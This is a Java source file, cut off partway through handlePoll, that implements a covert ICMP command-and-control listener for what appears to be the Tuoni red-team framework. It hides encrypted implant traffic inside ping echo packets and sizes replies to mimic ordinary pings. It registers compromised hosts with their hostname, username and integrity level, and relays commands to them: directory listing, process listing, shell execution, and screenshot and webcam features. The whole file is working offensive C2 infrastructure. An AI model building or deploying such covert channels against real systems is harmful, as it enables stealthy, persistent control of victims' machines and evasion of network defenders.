package com.icmpc2.plugin.listener;

import com.icmpc2.plugin.crypto.CryptoEngine;
import com.icmpc2.plugin.crypto.ProtocolKeyDerivation;
import com.icmpc2.plugin.crypto.XChaCha20Poly1305;
import com.icmpc2.plugin.protocol.IcmpCovertPacket;
import com.icmpc2.plugin.protocol.PacketCodec;
import com.shelldot.tuoni.plugin.sdk.command.ExecUnitType;
import com.shelldot.tuoni.plugin.sdk.common.AgentMetadata;
import com.shelldot.tuoni.plugin.sdk.common.Architecture;
import com.shelldot.tuoni.plugin.sdk.common.OperatingSystem;
import com.shelldot.tuoni.plugin.sdk.listener.Agent;
import com.shelldot.tuoni.plugin.sdk.listener.AgentResult;
import com.shelldot.tuoni.plugin.sdk.listener.ListenerContext;
import com.shelldot.tuoni.plugin.sdk.listener.SendStatus;
import com.shelldot.tuoni.plugin.sdk.listener.SerializedCommand;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.databind.node.ArrayNode;
import com.fasterxml.jackson.databind.node.ObjectNode;

import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Instant;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.Flow;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.function.Consumer;

public class IcmpSessionManager {

    private static final Logger log = LoggerFactory.getLogger(IcmpSessionManager.class);

    /* C agent TLV type constants (Windows layout) */
    private static final int TLV_TYPE_PARENT = 0x80;
    private static final int TLV_META_ROOT = 0x30 | TLV_TYPE_PARENT;  // 0xB0
    private static final int TLV_META_HOSTNAME = 0x31;
    private static final int TLV_META_USERNAME = 0x32;
    private static final int TLV_META_OS = 0x33;
    private static final int TLV_META_ARCH = 0x34;
    private static final int TLV_META_PID = 0x35;
    private static final int TLV_META_INTEGRITY = 0x36;
    private static final int TLV_META_AGENT_ID = 0x37;
    private static final int TLV_META_WORKDIR = 0x38;
    private static final int TLV_META_PROC = 0x39;

    /* Mac agent TLV type constants (GUID first, fields shifted) */
    private static final int TLV_META_MAC_GUID = 0x31;
    private static final int TLV_META_MAC_USERNAME = 0x32;
    private static final int TLV_META_MAC_HOSTNAME = 0x33;
    private static final int TLV_META_MAC_OS = 0x34;
    private static final int TLV_META_MAC_ARCH = 0x35;
    private static final int TLV_META_MAC_PID = 0x36;
    private static final int TLV_META_MAC_PROCNAME = 0x37;
    private static final int TLV_META_MAC_IPS = 0x38;
    private static final int TLV_META_MAC_AGENT_TYPE = 0x39;
    private static final int TLV_META_MAC_WORKDIR = 0x3B;
    private static final int TLV_META_MAC_INTEGRITY = 0x3C;

    /* C agent command/result TLV types */
    private static final int TLV_CMD_ROOT = 0x10 | TLV_TYPE_PARENT;    // 0x90
    private static final int TLV_CMD_ID = 0x11;
    private static final int TLV_CMD_TYPE = 0x12;
    private static final int TLV_CMD_DATA = 0x13;
    private static final int TLV_RESULT_ROOT = 0x20 | TLV_TYPE_PARENT; // 0xA0
    private static final int TLV_RESULT_ID = 0x21;
    private static final int TLV_RESULT_STATUS = 0x22;
    private static final int TLV_RESULT_DATA = 0x23;
    private static final int TLV_RESULT_ERROR = 0x24;

    /* Tuoni native command type codes (verified from server bytecode analysis) */
    private static final int TUONI_CMD_DIE = 1;
    private static final int TUONI_CMD_SLEEP = 2;
    private static final int TUONI_CMD_CD = 3;
    private static final int TUONI_CMD_LS = 4;
    private static final int TUONI_CMD_PS_LIST = 5;
    private static final int TUONI_CMD_EXEC = 7;   // run, cmd, powershell, sh all share typeCode 7

    private final ListenerContext listenerContext;
    private final CryptoEngine cryptoEngine;
    private final byte[] protocolSeed;
    private final byte[] tsMask;
    private final long payloadId;

    /* Pre-session init keys (daily rotation with ±1 day window) */
    private volatile byte[] initKeyToday;
    private volatile byte[] initKeyYesterday;
    private volatile byte[] initKeyTomorrow;
    private volatile int lastEpochDay;

    /**
     * Multi-agent support: each session key (srcIp:icmpId) can have MULTIPLE
     * sessions. Packets are routed by trying decryption against all sessions
     * for the key — the unique DH shared secret guarantees correct routing.
     */
    private final Map<String, List<IcmpSession>> sessions = new ConcurrentHashMap<>();

    private static volatile IcmpSessionManager activeInstance;
    public static IcmpSessionManager getActiveInstance() { return activeInstance; }

    /** Session timeout: remove sessions with no poll for this many seconds */
    private static final long SESSION_TIMEOUT_SECONDS = 3600; // 1 hour

    /* ── Rate limiting & flood protection ─────────────────────── */
    private static final int MAX_INIT_PER_IP_PER_MINUTE = 12;
    private static final int MAX_SESSIONS_PER_KEY = 200;
    private final Map<String, long[]> initRateTracker = new ConcurrentHashMap<>();

    /**
     * Tracks command IDs that were translated from native Tuoni commands.
     * Native command results need special handling since Tuoni's native result
     * handler can't parse our raw output format.
     * Map: commandId -> original Tuoni type code (for result formatting)
     */
    private final Map<Integer, Integer> nativeCommandIds = new ConcurrentHashMap<>();

    /**
     * Tracks the directory path used for native ls commands so we can include
     * the basedir in the structured Tuoni TLV result.
     */
    private final Map<Integer, String> nativeCommandPaths = new ConcurrentHashMap<>();

    /** Tracks file paths for exec unit commands (download/upload) for result handling */
    private final Map<Integer, String> execUnitCommandPaths = new ConcurrentHashMap<>();

    /* Session persistence — survives server restarts */
    private static final Path SESSION_DATA_DIR = Path.of("/app/data");
    private static final ObjectMapper mapper = new ObjectMapper();
    private final Path sessionFile;

    /**
     * Tracks which restored sessions have been re-subscribed to commands.
     * On first poll after a restart, we re-register the agent + subscribe.
     */
    private final Set<String> pendingResubscribe = ConcurrentHashMap.newKeySet();

    private final ScheduledExecutorService cleanupScheduler =
        Executors.newSingleThreadScheduledExecutor(r -> {
            Thread t = new Thread(r, "icmp-session-cleanup");
            t.setDaemon(true);
            return t;
        });

    public IcmpSessionManager(ListenerContext listenerContext, CryptoEngine cryptoEngine,
                              byte[] protocolSeed, long payloadId) {
        this.listenerContext = listenerContext;
        this.cryptoEngine = cryptoEngine;
        this.protocolSeed = protocolSeed.clone();
        this.tsMask = ProtocolKeyDerivation.deriveTimestampMask(protocolSeed);
        this.payloadId = payloadId;
        this.sessionFile = SESSION_DATA_DIR.resolve("icmp-listener-" + payloadId + "-sessions.json");
        refreshInitKeys();
        loadPersistedSessions();
        cleanupScheduler.scheduleAtFixedRate(this::periodicCleanup, 5, 5, TimeUnit.MINUTES);
        activeInstance = this;
    }

    public void shutdown() {
        cleanupScheduler.shutdownNow();
        persistSessions();
        if (activeInstance == this) activeInstance = null;
    }

    public IcmpSession findSessionByAgentGuid(String guid) {
        for (List<IcmpSession> list : sessions.values()) {
            for (IcmpSession s : list) {
                if (guid.equals(s.getAgentGuid()) && s.getState() == IcmpSession.State.ACTIVE) {
                    return s;
                }
            }
        }
        return null;
    }

    private void refreshInitKeys() {
        int today = ProtocolKeyDerivation.getEpochDay();
        byte[] serverPubkey = cryptoEngine.getPublicKey();
        initKeyToday = ProtocolKeyDerivation.deriveInitKey(serverPubkey, protocolSeed, today);
        initKeyYesterday = ProtocolKeyDerivation.deriveInitKey(serverPubkey, protocolSeed, today - 1);
        initKeyTomorrow = ProtocolKeyDerivation.deriveInitKey(serverPubkey, protocolSeed, today + 1);
        lastEpochDay = today;
        log.info("Init keys rotated for epochDay={}", today);
    }

    private void ensureKeysRotated() {
        int today = ProtocolKeyDerivation.getEpochDay();
        if (today != lastEpochDay)
            refreshInitKeys();
    }

    /* ── Session persistence ─────────────────────────────────────── */

    /**
     * Persist all active sessions to disk with HMAC integrity.
     * Format: [32-byte HMAC-SHA256][JSON payload]
     * HMAC key is derived from the protocol seed to detect tampering.
     */
    private void persistSessions() {
        try {
            Files.createDirectories(SESSION_DATA_DIR);
            ArrayNode array = mapper.createArrayNode();
            for (List<IcmpSession> sessionList : sessions.values()) {
                for (IcmpSession s : sessionList) {
                    if (s.getState() == IcmpSession.State.INIT) continue;
                    ObjectNode node = mapper.createObjectNode();
                    node.put("sessionKey", s.getSessionKey());
                    node.put("srcIp", s.getSrcIp());
                    node.put("sharedSecret", Base64.getEncoder().encodeToString(s.getSharedSecret()));
                    node.put("tsMask", Base64.getEncoder().encodeToString(s.getTsMask()));
                    if (s.getAgentGuid() != null) {
                        node.put("agentGuid", s.getAgentGuid());
                    }
                    node.put("gcmAgent", s.isGcmAgent());
                    node.put("agentOwnsKey", s.isAgentOwnsKey());
                    array.add(node);
                }
            }
            byte[] jsonBytes = mapper.writeValueAsBytes(array);
            byte[] hmac = computeSessionHmac(jsonBytes);
            byte[] output = new byte[32 + jsonBytes.length];
            System.arraycopy(hmac, 0, output, 0, 32);
            System.arraycopy(jsonBytes, 0, output, 32, jsonBytes.length);
            Files.write(sessionFile, output);
            log.debug("Persisted {} sessions", array.size());
        } catch (Exception e) {
            log.error("Failed to persist sessions", e);
        }
    }

    private void loadPersistedSessions() {
        try {
            if (!Files.exists(sessionFile)) return;

            byte[] raw = Files.readAllBytes(sessionFile);
            byte[] jsonBytes;

            if (raw.length > 32) {
                byte[] storedHmac = Arrays.copyOfRange(raw, 0, 32);
                jsonBytes = Arrays.copyOfRange(raw, 32, raw.length);
                byte[] expectedHmac = computeSessionHmac(jsonBytes);
                if (!java.security.MessageDigest.isEqual(storedHmac, expectedHmac)) {
                    /* Try legacy format (plain JSON, no HMAC) */
                    jsonBytes = raw;
                    log.info("Migrating session file from legacy format");
                }
            } else {
                jsonBytes = raw;
            }

            JsonNode array = mapper.readTree(jsonBytes);
            if (!array.isArray()) {
                log.warn("Session file invalid format");
                return;
            }

            int loaded = 0;
            for (JsonNode node : array) {
                try {
                    String sessionKey = node.get("sessionKey").asText();
                    String srcIp = node.get("srcIp").asText();
                    byte[] sharedSecret = Base64.getDecoder().decode(node.get("sharedSecret").asText());
                    byte[] storedTsMask = node.has("tsMask")
                        ? Base64.getDecoder().decode(node.get("tsMask").asText())
                        : tsMask;

                    IcmpSession session = new IcmpSession(sessionKey, srcIp, sharedSecret, storedTsMask);
                    session.setState(IcmpSession.State.ESTABLISHED);

                    if (node.has("agentGuid") && !node.get("agentGuid").isNull()) {
                        session.setAgentGuid(node.get("agentGuid").asText());
                    }
                    if (node.has("gcmAgent")) {
                        session.setGcmAgent(node.get("gcmAgent").asBoolean());
                    }
                    if (node.has("agentOwnsKey")) {
                        session.setAgentOwnsKey(node.get("agentOwnsKey").asBoolean());
                    }

                    sessions.computeIfAbsent(sessionKey, k -> new java.util.concurrent.CopyOnWriteArrayList<>()).add(session);
                    if (session.getAgentGuid() != null) {
                        pendingResubscribe.add(session.getAgentGuid());
                    }
                    loaded++;
                } catch (Exception e) {
                    log.warn("Failed to restore session entry: {}", e.getMessage());
                }
            }
            if (loaded > 0) log.info("Restored {} sessions", loaded);
        } catch (Exception e) {
            log.error("Failed to load persisted sessions", e);
        }
    }

    private byte[] computeSessionHmac(byte[] data) {
        try {
            javax.crypto.Mac mac = javax.crypto.Mac.getInstance("HmacSHA256");
            mac.init(new javax.crypto.spec.SecretKeySpec(protocolSeed, "HmacSHA256"));
            return mac.doFinal(data);
        } catch (Exception e) {
            throw new RuntimeException("HMAC computation failed", e);
        }
    }

    /**
     * Called on first successful poll from a restored session.
     * Re-registers the agent with Tuoni and re-subscribes to its command queue.
     */
    private void resubscribeRestoredSession(IcmpSession session, Consumer<byte[]> sendReply) {
        String agentGuidStr = session.getAgentGuid();
        if (agentGuidStr == null) {
            log.warn("Cannot resubscribe session {} — no agentGuid persisted", session.getSessionKey());
            return;
        }
        if (!pendingResubscribe.remove(agentGuidStr)) return;  // Already done

        try {
            UUID agentGuid = UUID.fromString(agentGuidStr);
            Optional<Agent> agentOpt = listenerContext.findRegisteredAgent(agentGuid);
            if (agentOpt.isEmpty()) {
                log.warn("Agent {} not found in Tuoni after restart — will wait for re-checkin", agentGuidStr);
                return;
            }
            Agent foundAgent = agentOpt.get();
            AgentMetadata meta = foundAgent.getLatestAgentMetadata();

            /* Re-register to associate with the current listener instance.
             * After server restart, the listener gets a new ID. Without re-registration
             * the agent is orphaned (no listener, no available commands). */
            Agent agent = listenerContext.registerAgent(agentGuid, meta);
            session.setAgent(agent);
            session.setState(IcmpSession.State.ACTIVE);

            if (meta.aesKey() != null && meta.aesKey().hasRemaining()) {
                ByteBuffer keyBuf = meta.aesKey().duplicate();
                keyBuf.rewind();
                byte[] keyBytes = new byte[keyBuf.remaining()];
                keyBuf.get(keyBytes);
                session.setTuoniAesKey(keyBytes);
                if (meta.encryptionAlgorithm() == com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_GCM) {
                    session.setGcmAgent(true);
                }
            } else if (!session.isGcmAgent()) {
                byte[] cbcKey = new byte[16];
                new java.security.SecureRandom().nextBytes(cbcKey);
                session.setTuoniAesKey(cbcKey);
                AgentMetadata cbcMeta = meta.toBuilder()
                    .encryptionAlgorithm(com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_CBC)
                    .aesKey(ByteBuffer.wrap(cbcKey))
                    .build();
                agent = listenerContext.registerAgent(agentGuid, cbcMeta);
                session.setAgent(agent);
                log.info("Injected CBC key for restored session {} (no existing key)", agentGuidStr);
            }

            subscribeToCommands(session, sendReply);
            log.info("Restored session {} for agent {} after server restart (gcm={}, hasKey={})",
                session.getSessionKey(), agentGuidStr, session.isGcmAgent(),
                session.getTuoniAesKey() != null);
        } catch (Exception e) {
            log.error("Failed to resubscribe restored session {}: {}",
                session.getSessionKey(), e.getMessage());
        }
    }

    /**
     * @param rawData     raw ICMP echo request data bytes (for C2 decryption AND echo mimicry)
     * @param sendReply   callback to send ICMP echo reply data
     */
    public void handlePacket(String srcIp, int icmpId, int icmpSeq,
                             byte[] rawData, Consumer<byte[]> sendReply) {
        String sessionKey = srcIp + ":" + icmpId;
        int requestDataLen = rawData.length;
        log.debug("handlePacket: key={} dataLen={}", sessionKey, requestDataLen);

        /* Try session-level decryption against ALL sessions for this key */
        List<IcmpSession> sessionList = sessions.get(sessionKey);
        if (sessionList != null) {
            for (IcmpSession session : sessionList) {
                if (session.getState() == IcmpSession.State.INIT) continue;
                IcmpCovertPacket packet = session.tryDecrypt(rawData);
                if (packet != null) {
                    if (!session.validateSeqNum(packet.seqNum())) {
                        log.warn("Replay detected from {}, seq={}", sessionKey, packet.seqNum());
                        return;
                    }
                    log.debug("Session decrypt OK: key={} msgType=0x{} seq={}",
                        sessionKey, Integer.toHexString(packet.msgType()), packet.seqNum());
                    session.touchLastSeen();
                    dispatchSessionPacket(session, packet, sendReply, requestDataLen, rawData);
                    return;
                }
            }
        }

        /* Try pre-session init key (with daily rotation window) */
        ensureKeysRotated();
        IcmpCovertPacket initPacket = tryInitDecrypt(rawData);
        if (initPacket != null) {
            if (!checkInitRateLimit(srcIp)) {
                log.warn("INIT rate limit exceeded for {}", srcIp);
                return;
            }
            handleKeyExchange(sessionKey, srcIp, initPacket, sendReply, requestDataLen);
            return;
        }

        log.debug("Packet from {} not ours", sessionKey);
    }

    private boolean checkInitRateLimit(String srcIp) {
        long now = System.currentTimeMillis();
        long[] timestamps = initRateTracker.computeIfAbsent(srcIp,
            k -> new long[MAX_INIT_PER_IP_PER_MINUTE]);
        synchronized (timestamps) {
            int oldest = 0;
            long oldestTime = Long.MAX_VALUE;
            int count = 0;
            for (int i = 0; i < timestamps.length; i++) {
                if (now - timestamps[i] < 60_000) count++;
                if (timestamps[i] < oldestTime) {
                    oldestTime = timestamps[i];
                    oldest = i;
                }
            }
            if (count >= MAX_INIT_PER_IP_PER_MINUTE) return false;
            timestamps[oldest] = now;
            return true;
        }
    }

    private IcmpCovertPacket tryInitDecrypt(byte[] rawData) {
        IcmpCovertPacket pkt;
        pkt = PacketCodec.tryDecode(initKeyToday, tsMask, rawData);
        if (pkt != null) return pkt;
        pkt = PacketCodec.tryDecode(initKeyYesterday, tsMask, rawData);
        if (pkt != null) return pkt;
        pkt = PacketCodec.tryDecode(initKeyTomorrow, tsMask, rawData);
        return pkt;
    }

    private void dispatchSessionPacket(IcmpSession session, IcmpCovertPacket packet,
                                       Consumer<byte[]> sendReply, int requestDataLen,
                                       byte[] originalRequestData) {
        try {
            dispatchSessionPacketInner(session, packet, sendReply, requestDataLen, originalRequestData);
        } catch (Exception e) {
            log.error("dispatch failed for session={} msgType=0x{} — recovering",
                session.getSessionKey(), Integer.toHexString(packet.msgType()), e);
        }
    }

    private void dispatchSessionPacketInner(IcmpSession session, IcmpCovertPacket packet,
                                       Consumer<byte[]> sendReply, int requestDataLen,
                                       byte[] originalRequestData) {
        log.debug("dispatch: session={} msgType=0x{} seq={} flags=0x{} payloadLen={}",
            session.getSessionKey(), Integer.toHexString(packet.msgType()),
            packet.seqNum(), Integer.toHexString(packet.flags()),
            packet.payloadLength());

        int msgType = packet.msgType();
        int flags = packet.flags();

        int osDefault = getOsDefaultSize(session);

        /* Handle fragmentation for MSG_RESULT and MSG_CHECKIN */
        if (msgType == IcmpCovertPacket.MSG_RESULT || msgType == IcmpCovertPacket.MSG_CHECKIN) {
            byte[] reassembled = session.handleFragment(flags, msgType, packet.payload());
            if (reassembled == null) {
                /* Fragment in progress — ACK must match request size */
                log.debug("Fragment received, reassembly in progress for {}",
                    session.getSessionKey());
                byte[] ack = session.encodePacket(IcmpCovertPacket.MSG_ACK,
                    IcmpCovertPacket.FLAG_SINGLE, (short) 0, null,
                    requestDataLen, osDefault);
                sendReply.accept(ack);
                return;
            }
            /* Reassembly complete - create a synthetic single-packet for processing */
            IcmpCovertPacket complete = new IcmpCovertPacket(
                packet.maskedTimestamp(), packet.seqNum(), msgType,
                IcmpCovertPacket.FLAG_SINGLE, packet.fragId(),
                reassembled.length, reassembled);
            switch (msgType) {
                case IcmpCovertPacket.MSG_RESULT -> handleResult(session, complete, sendReply, requestDataLen);
                case IcmpCovertPacket.MSG_CHECKIN -> handleCheckin(session, complete, sendReply, requestDataLen);
            }
            return;
        }

        /* Non-fragmentable message types */
        switch (msgType) {
            case IcmpCovertPacket.MSG_POLL -> handlePoll(session, packet, sendReply, requestDataLen, originalRequestData);
            case IcmpCovertPacket.MSG_HEARTBEAT -> handleHeartbeat(session, sendReply, requestDataLen, originalRequestData);
            default -> log.debug("Unknown msg type: 0x{}", Integer.toHexString(msgType));
        }
    }

    private void handleKeyExchange(String sessionKey, String srcIp,
                                   IcmpCovertPacket packet, Consumer<byte[]> sendReply,
                                   int requestDataLen) {
        if (packet.msgType() != IcmpCovertPacket.MSG_INIT_REQ) return;
        if (packet.payloadLength() != 32) {
            log.warn("Invalid INIT_REQ payload length: {}", packet.payloadLength());
            return;
        }

        /* Enforce max sessions per key to prevent memory exhaustion */
        List<IcmpSession> existing = sessions.get(sessionKey);
        if (existing != null && existing.size() >= MAX_SESSIONS_PER_KEY) {
            cleanupStaleSessions(sessionKey);
            existing = sessions.get(sessionKey);
            if (existing != null && existing.size() >= MAX_SESSIONS_PER_KEY) {
                log.warn("Max sessions ({}) reached for key={}", MAX_SESSIONS_PER_KEY, sessionKey);
                return;
            }
        }

        byte[] agentPublicKey = packet.payload();

        byte[] serverPublicKey = new byte[32];
        byte[] sharedSecret = new byte[32];
        byte[] serverPrivateKeyPkcs8 = cryptoEngine.generateKeyPairReturnPrivate(serverPublicKey);
        cryptoEngine.deriveSharedSecret(sharedSecret, serverPrivateKeyPkcs8, agentPublicKey);

        IcmpSession session = new IcmpSession(sessionKey, srcIp, sharedSecret, tsMask);
        session.setState(IcmpSession.State.ESTABLISHED);
        sessions.computeIfAbsent(sessionKey, k -> new java.util.concurrent.CopyOnWriteArrayList<>()).add(session);
        cleanupStaleSessions(sessionKey);
        persistSessions();

        log.info("Key exchange completed: {} ({} session(s))",
            sessionKey, sessions.getOrDefault(sessionKey, List.of()).size());

        ensureKeysRotated();
        byte[] response = PacketCodec.encode(initKeyToday, tsMask, 0,
            IcmpCovertPacket.MSG_INIT_RSP, IcmpCovertPacket.FLAG_SINGLE,
            (short) 0, serverPublicKey,
            requestDataLen, PacketCodec.DEFAULT_LINUX_SIZE);
        sendReply.accept(response);

        Arrays.fill(serverPrivateKeyPkcs8, (byte) 0);
    }

    /**
     * Remove stale sessions for a given session key. Called after a new key exchange
     * to prevent unbounded session accumulation. Removes sessions that have not been
     * seen within SESSION_TIMEOUT_SECONDS, keeping at least the newest session.
     */
    private void cleanupStaleSessions(String sessionKey) {
        List<IcmpSession> list = sessions.get(sessionKey);
        if (list == null || list.size() <= 1) return;

        long now = System.currentTimeMillis() / 1000;
        List<IcmpSession> stale = new ArrayList<>();

        for (IcmpSession s : list) {
            long age = now - s.getLastSeenEpochSeconds();
            if (age > SESSION_TIMEOUT_SECONDS && s.getState() != IcmpSession.State.ESTABLISHED) {
                stale.add(s);
            }
        }

        /* Never remove ALL sessions — keep at least the newest */
        if (!stale.isEmpty() && stale.size() < list.size()) {
            list.removeAll(stale);
            log.info("Cleaned up {} stale session(s) for key={} ({} remaining)",
                stale.size(), sessionKey, list.size());
        }
    }

    private void periodicCleanup() {
        try {
            int totalRemoved = 0;
            for (String key : sessions.keySet()) {
                List<IcmpSession> list = sessions.get(key);
                if (list == null) continue;
                int before = list.size();
                cleanupStaleSessions(key);
                int after = list.size();
                totalRemoved += (before - after);
                if (list.isEmpty()) sessions.remove(key);
            }
            initRateTracker.entrySet().removeIf(e -> {
                long now = System.currentTimeMillis();
                for (long ts : e.getValue()) {
                    if (now - ts < 120_000) return false;
                }
                return true;
            });
            if (totalRemoved > 0) {
                log.info("Periodic cleanup: removed {} stale sessions", totalRemoved);
                persistSessions();
            }
        } catch (Exception e) {
            log.warn("Periodic cleanup error", e);
        }
    }

    private void handleCheckin(IcmpSession session, IcmpCovertPacket packet,
                               Consumer<byte[]> sendReply, int requestDataLen) {
        if (session.getState() != IcmpSession.State.ESTABLISHED) {
            log.debug("Checkin from non-established session: {}", session.getSessionKey());
            return;
        }

        try {
            byte[] payload = packet.payload();
            if (payload == null || payload.length == 0) {
                log.warn("Checkin payload is empty for {}", session.getSessionKey());
                return;
            }

            log.info("Checkin payload from {}: {} bytes, first16={}",
                session.getSessionKey(), payload.length,
                bytesToHex(payload.length > 16 ? Arrays.copyOf(payload, 16) : payload));

            /*
             * Try SDK's native metadata parser first. When the shellcode forwards
             * the agent's raw metadata (from pipe TLV 0x21), readMetadata() handles
             * all the parsing including AES key extraction. This enables the server
             * to encrypt commands, which the commercial agent requires.
             */
            boolean registeredViaSdk = false;
            try {
                Optional<AgentMetadata> sdkMeta = listenerContext.readMetadata(ByteBuffer.wrap(payload));
                if (sdkMeta.isPresent()) {
                    AgentMetadata metadata = sdkMeta.get();
                    log.info("SDK readMetadata succeeded: guid={} hostname={} os={} encryption={} hasAesKey={}",
                        metadata.guid(), metadata.hostname(), metadata.os(),
                        metadata.encryptionAlgorithm(),
                        metadata.aesKey() != null && metadata.aesKey().hasRemaining());

                    Agent agent = listenerContext.findRegisteredAgent(metadata.guid())
                        .orElseGet(() -> {
                            try {
                                return listenerContext.registerAgent(metadata.guid(), metadata);
                            } catch (Exception e) {
                                throw new RuntimeException("Failed to register agent " + metadata.guid(), e);
                            }
                        });

                    session.setAgent(agent);
                    session.setAgentGuid(metadata.guid().toString());
                    session.setState(IcmpSession.State.ACTIVE);

                    /* Track GCM agents and save their AES key for command re-encryption.
                     * submitSerializedRequest always corrupts GCM→CBC, so outbound commands
                     * arrive CBC-encrypted and must be re-encrypted to GCM before delivery.
                     * AES key is stored for all agent types to enable sleep command detection. */
                    if (metadata.encryptionAlgorithm() == com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_GCM) {
                        session.setGcmAgent(true);
                    }
                    if (metadata.aesKey() != null && metadata.aesKey().hasRemaining()) {
                        /* Agent has its own AES key (COM/DEF agent).
                         * Commands arrive CBC-encrypted from Tuoni and should be
                         * passed through to the agent as-is — the agent decrypts. */
                        ByteBuffer keyBuf = metadata.aesKey().duplicate();
                        keyBuf.rewind();
                        byte[] keyBytes = new byte[keyBuf.remaining()];
                        keyBuf.get(keyBytes);
                        session.setTuoniAesKey(keyBytes);
                        session.setAgentOwnsKey(true);
                    } else {
                        /* Agent has no AES key (e.g. Mac agent). Tuoni's CryptoService
                         * still CBC-encrypts commands even for NONE agents, using a key
                         * we don't know. Fix: generate our own CBC key and re-register
                         * so command decryption is possible. */
                        byte[] cbcKey = new byte[16];
                        new java.security.SecureRandom().nextBytes(cbcKey);
                        session.setTuoniAesKey(cbcKey);
                        session.setAgentOwnsKey(false);
                        AgentMetadata cbcMeta = metadata.toBuilder()
                            .encryptionAlgorithm(com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_CBC)
                            .aesKey(ByteBuffer.wrap(cbcKey))
                            .build();
                        listenerContext.registerAgent(metadata.guid(), cbcMeta);
                        log.info("Injected CBC key for agent {} (SDK path, no existing key)", metadata.guid());
                    }

                    persistSessions();
                    log.info("Agent registered via SDK metadata: {} from {} (encryption={}, gcmAgent={}, hasKey={})",
                        metadata.guid(), session.getSrcIp(), metadata.encryptionAlgorithm(),
                        session.isGcmAgent(), session.getTuoniAesKey() != null);
                    subscribeToCommands(session, sendReply);
                    registeredViaSdk = true;
                } else {
                    log.info("SDK readMetadata returned empty — falling back to custom parser");
                }
            } catch (Exception e) {
                log.info("SDK readMetadata failed ({}), falling back to custom parser", e.getMessage());
            }

            /* Fallback: parse our custom TLV 0xB0 metadata format (from shellcode-gathered metadata) */
            if (!registeredViaSdk) {
                ParsedMetadata meta = parseMetadataTlv(payload);
                if (meta == null) {
                    log.warn("Failed to parse metadata TLV for {}", session.getSessionKey());
                    return;
                }

                log.info("Checkin (custom format) from {}: hostname={} username={} os={} arch={} pid={}",
                    session.getSessionKey(), meta.hostname, meta.username,
                    meta.osInfo, meta.arch, meta.pid);

                UUID agentGuid;
                if (meta.agentId != null && meta.agentId.length == 16) {
                    agentGuid = uuidFromBytes(meta.agentId);
                } else {
                    agentGuid = UUID.randomUUID();
                }

                OperatingSystem detectedOs = detectOs(meta.osInfo);
                String agentType = (meta.agentType != null && !meta.agentType.isEmpty()) ? meta.agentType : "ICMP";

                byte[] macCbcKey = new byte[16];
                new java.security.SecureRandom().nextBytes(macCbcKey);

                AgentMetadata.Builder builder = AgentMetadata.builder(agentGuid)
                    .hostname(meta.hostname)
                    .username(meta.username)
                    .pid(meta.pid)
                    .os(detectedOs)
                    .processArch(detectArch(meta.arch))
                    .osArch(detectArch(meta.arch))
                    .integrity(integrityToString(meta.integrity))
                    .agentType(agentType)
                    .agentVersion(1)
                    .encryptionAlgorithm(com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_CBC)
                    .aesKey(ByteBuffer.wrap(macCbcKey))
                    .payloadId(payloadId)
                    .workingDir(meta.workingDir)
                    .proc(meta.procName)
                    .ips(meta.ips != null && !meta.ips.isEmpty() ? meta.ips : session.getSrcIp())
                    .features(List.of("shell", "screenshot", "webcam", "spawn", "screen-tracker"))
                    .customProperties(java.util.Map.of("realArch", meta.arch != null ? meta.arch : "unknown"))
                    .capabilities(new AgentMetadata.CapabilitiesImpl(
                        Set.of(),
                        Set.of()
                    ));

                AgentMetadata agentMetadata = builder.build();
                session.setTuoniAesKey(macCbcKey);
                session.setAgentOwnsKey(false); /* Listener-generated key for custom agent */
                log.info("Registering agent {} with Tuoni (CBC key set, session={}, hasKey={}, agentOwnsKey=false)",
                    agentGuid, System.identityHashCode(session), session.getTuoniAesKey() != null);

                Agent agent = listenerContext.registerAgent(agentGuid, agentMetadata);
                session.setAgent(agent);
                session.setAgentGuid(agentGuid.toString());
                session.setState(IcmpSession.State.ACTIVE);
                persistSessions();
                log.info("Agent registered (custom): {} from {}", agentGuid, session.getSrcIp());
                subscribeToCommands(session, sendReply);
            }

        } catch (Exception e) {
            log.error("Error handling checkin from {}", session.getSessionKey(), e);
        }

        int osDefault = getOsDefaultSize(session);
        byte[] ack = session.encodePacket(IcmpCovertPacket.MSG_ACK,
                                           IcmpCovertPacket.FLAG_SINGLE, (short) 0, null,
                                           requestDataLen, osDefault);
        sendReply.accept(ack);
    }

    private void handlePoll(IcmpSession session, IcmpCovertPacket packet,
                            Consumer<byte[]> sendReply, int requestDataLen,
                            byte[] originalRequestData) {
        /* If this session was restored from disk, reconnect it to Tuoni on first poll */
        if (session.getAgentGuid() != null && pendingResubscribe.contains(session.getAgentGuid())) {
            resubscribeRestoredSession(session, sendReply);
        }

        notifyAgentCallback(session);

        int osDefault = getOsDefaultSize(session);

        /* Priority 0: Send pending beacon config update to shellcode.
         * Check system property first (set by IcmpCommandPlugin across classloader boundary). */
        String beaconProp = System.getProperty("icmp.beacon.update." + session.getAgentGuid());
        if (beaconProp != null) {
            System.clearProperty("icmp.beacon.update." + session.getAgentGuid());
            try {
                String[] parts = beaconProp.split(",");
                int minMs = Integer.parseInt(parts[0]);
                int maxMs = Integer.parseInt(parts[1]);
                session.setPendingBeaconUpdate(minMs, maxMs);
                log.info("Picked up beacon update from command plugin for {}: {}ms-{}ms",
                    session.getAgentGuid(), minMs, maxMs);

                /* Also update server-side sleep metadata so the GUI shows correct timer */
                updateSleepMetadata(session, minMs, maxMs - minMs);
            } catch (Exception e) {
                log.warn("Failed to parse beacon update property: {}", beaconProp);
            }
        }

        String cdProp = System.getProperty("icmp.cd.update." + session.getAgentGuid());
        if (cdProp != null) {
            System.clearProperty("icmp.cd.update." + session.getAgentGuid());
            try {
                Agent agent = session.getAgent();
                AgentMetadata meta = agent.getLatestAgentMetadata();
                byte[] savedKeyBytes = null;
                com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm savedAlg = null;
                if (meta.aesKey() != null && meta.aesKey().hasRemaining()) {
